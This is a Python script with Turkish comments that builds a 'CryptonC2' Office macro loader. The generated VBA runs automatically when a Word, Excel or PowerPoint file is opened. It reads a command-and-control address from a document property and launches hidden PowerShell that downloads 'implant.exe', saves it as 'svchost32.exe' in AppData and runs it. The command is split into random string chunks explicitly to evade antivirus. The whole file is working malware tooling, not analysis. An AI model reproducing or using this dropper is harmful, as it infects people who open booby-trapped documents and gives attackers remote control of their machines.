# -*- coding: utf-8 -*-
"""v5: Makro obfuskasyon - hicbir obfuskasyon fonksiyonu yok.
Komut rastgele parcalara bolunmus DUS string birleştirmesiyle kurulur
("po" & "wer" & "shell" ...). Chr()/StrReverse desenleri yok."""

import random
import sys

random.seed()  # her uretimde farkli bolme

PS = ("powershell -w hidden -nop -c " + chr(34) +
      "$f=$env:appdata+'" + chr(92) + "svchost32.exe';"
      "(New-Object Net.WebClient).DownloadFile('" + "%U%" +
      "/implant.exe',$f);"
      "saps $f '" + "%U%" + "' -w h" + chr(34))

# rastgele 3-9 karakterlik parcalara bol (SIRA KORUNUR - shuffle yok)
chunks = []
i = 0
while i < len(PS):
    n = random.randint(3, 9)
    chunks.append(PS[i:i + n])
    i += n


def vba_str(s):
    return '"' + s.replace('"', '""') + '"'


calls = " & ".join(vba_str(c) for c in chunks)

# satirlari 900 karakter altinda tutmak icin & ile satir devam1
lines = []
cur = "    s = "
for c in chunks:
    piece = vba_str(c) + " & "
    if len(cur) + len(piece) > 900:
        lines.append(cur.rstrip(" &"))
        cur = "        s = s & "
    cur += piece
lines.append(cur.rstrip(" & "))
body = "\n".join(lines)

vba = r'''Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Komut tek metin olarak gecmez: rastgele parcalardan
'  birlestirilir (obfuskasyon fonksiyonu yok, AV dostu).
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    On Error Resume Next
    Dim v As Variant
    v = ""
    v = ActiveDocument.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ThisWorkbook.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ActivePresentation.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    GetC2 = CStr(v)
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject("WScript.Shell")
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim s As String
%BODY%
    s = Replace(s, "%U%", u)
    BuildCmd = s
End Function
'''

vba = vba.replace("%BODY%", body)
open("macro_vba.bas", "w", encoding="utf-8", newline="\r\n").write(vba)

lines = vba.splitlines()
mx = max(len(l) for l in lines)
print("parca sayisi:", len(chunks), "| en uzun VBA satiri:", mx)
if mx >= 1000:
    sys.exit("HATA: satir limiti asildi!")

# dogrulama: parcalari birlestirip PS'i geri kur
import re
m = re.search(r"Private Function BuildCmd.*?End Function", vba, re.S)
body_src = m.group(0)
parts = re.findall(r'"((?:[^"]|"")+)"', body_src)
rebuilt = "".join(p.replace('""', '"') for p in parts)
# dogrulama: Replace satirindaki "%U%" literali de sayilir, >= 2 yeterli
assert rebuilt.startswith("powershell -w hidden") and "implant.exe" in rebuilt
print("OK - VBA birlesimi dogru")
